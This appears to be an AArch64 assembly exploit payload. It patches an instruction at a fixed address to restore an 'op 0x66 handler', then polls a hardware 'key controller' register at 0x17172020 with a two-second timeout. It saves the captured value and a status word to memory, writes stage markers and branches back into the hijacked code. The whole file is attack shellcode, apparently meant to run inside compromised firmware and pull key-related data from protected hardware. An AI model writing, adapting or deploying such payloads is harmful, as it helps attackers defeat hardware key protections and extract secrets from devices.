.section .text
.global payload
payload:
    /* restore the op 0x66 handler */
    movz x11, #0x02D0
    movk x11, #0x1FCF, lsl #16
    movk x11, #0x4, lsl #32
    movz w12, #0x03E4
    movk w12, #0xAA00, lsl #16
    str  w12, [x11]
    dsb  sy
    ic   iallu
    dsb  sy
    isb

    /* stage 1 */
    movz x9, #0x02C0
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x1111
    movk w10, #0x1111, lsl #16
    str  w10, [x9]

    /* save handler x0/x30 */
    movz x9, #0x0220
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    str  x0, [x9]
    str  x30, [x9, #8]

    /* poll the key controller at 0x17172020 for a nonzero high half */
    movz x9, #0x2020
    movk x9, #0x1717, lsl #16
    mrs  x15, cntvct_el0
    movz x16, #0xF980
    movk x16, #0x337, lsl #16       /* 54,000,000 ticks ~= 2 s at 27 MHz */
1:
    ldr  w13, [x9]
    and  w14, w13, #0xffff
    sub  w14, w14, #1
    cmp  w14, #3
    b.hi 2f
    lsr  w14, w13, #16
    cbnz w14, 3f
2:
    mrs  x17, cntvct_el0
    sub  x17, x17, x15
    cmp  x17, x16
    b.lo 1b
    movz w13, #0x0001
    movk w13, #0xDEAD, lsl #16       /* timeout sentinel */

3:
    /* store captured register and status */
    movz x9, #0x0200
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    str  w13, [x9]
    movz w14, #0x0001
    movk w14, #0xDEAD, lsl #16
    cmp  w13, w14
    b.eq 3f
    movz w14, #0x5A5A
    movk w14, #0xC0DE, lsl #16
    b    4f
3:
    movz w14, #0x0001
    movk w14, #0xDEAD, lsl #16
4:
    str  w14, [x9, #4]

    /* stage 2: capture finished */
    movz x9, #0x02C4
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x2222
    movk w10, #0x2222, lsl #16
    str  w10, [x9]

    /* restore handler x0/x30 */
    movz x9, #0x0220
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    ldr  x0, [x9]
    ldr  x30, [x9, #8]

    /* stage 3 */
    movz x9, #0x02C8
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x3333
    movk w10, #0x3333, lsl #16
    str  w10, [x9]
    dsb  sy

    mov  x4, x0
    movz x11, #0x02D4
    movk x11, #0x1FCF, lsl #16
    movk x11, #0x1, lsl #32
    br   x11
